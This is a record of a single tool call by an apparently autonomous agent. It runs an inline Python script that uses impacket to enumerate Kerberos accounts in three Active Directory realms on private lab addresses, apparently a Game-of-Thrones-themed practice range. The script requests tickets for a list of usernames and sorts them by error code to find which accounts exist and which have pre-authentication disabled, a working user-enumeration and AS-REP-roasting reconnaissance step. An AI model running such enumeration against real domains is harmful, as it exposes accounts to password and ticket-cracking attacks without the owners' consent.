# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nimport inspect\nfrom impacket.krb5.kerberosv5 import getKerberosTGT\nfrom impacket.krb5.types import Principal\nprint('sig:', inspect.signature(getKerberosTGT))\nusers=['administrator','guest','krbtgt','jon.snow','arya.stark','sansa.stark','bran.stark','eddard.stark','catelyn.stark','robb.stark','brandon.stark','benjen.stark','robert.baratheon','cersei.lannister','jaime.lannister','tywin.lannister','tyrion.lannister','joffrey.baratheon','samwell.tarly','jeor.mormont','hodor','theon.greyjoy','roose.bolton','ramsay.bolton','petyr.baelish','sandor.clegane','daenerys.targaryen','khal.drogo','jorah.mormont','sql_svc','vagrant']\nfor realm,ip in [('SEVENKINGDOMS.LOCAL','192.168.56.10'),('NORTH.SEVENKINGDOMS.LOCAL','192.168.56.11'),('ESSOS.LOCAL','192.168.56.12')]:\n    exists=[]; nopre=[]; codes={}\n    for u in users:\n        try:\n            getKerberosTGT(Principal(u,''), '', realm, b'', b'', None, kdcHost=ip, requestPAC=False)\n            nopre.append(u)\n        except Exception as e:\n            code=None\n            try: code=e.getErrorCode()\n            except Exception: pass\n            codes[u]=code\n            if code==25: exists.append(u)\n    print('='*18, realm)\n    print('  EXISTS(preauth required):', exists)\n    print('  NO_PREAUTH:', nopre)\n    uniq={}\n    for u,c in codes.items(): uniq.setdefault(c,[]).append(u)\n    for c,us in uniq.items(): print(f'   code {c}: {us}')\nPY","timeout":240},"identifier":"kerberos_user_enum_v2"}
```

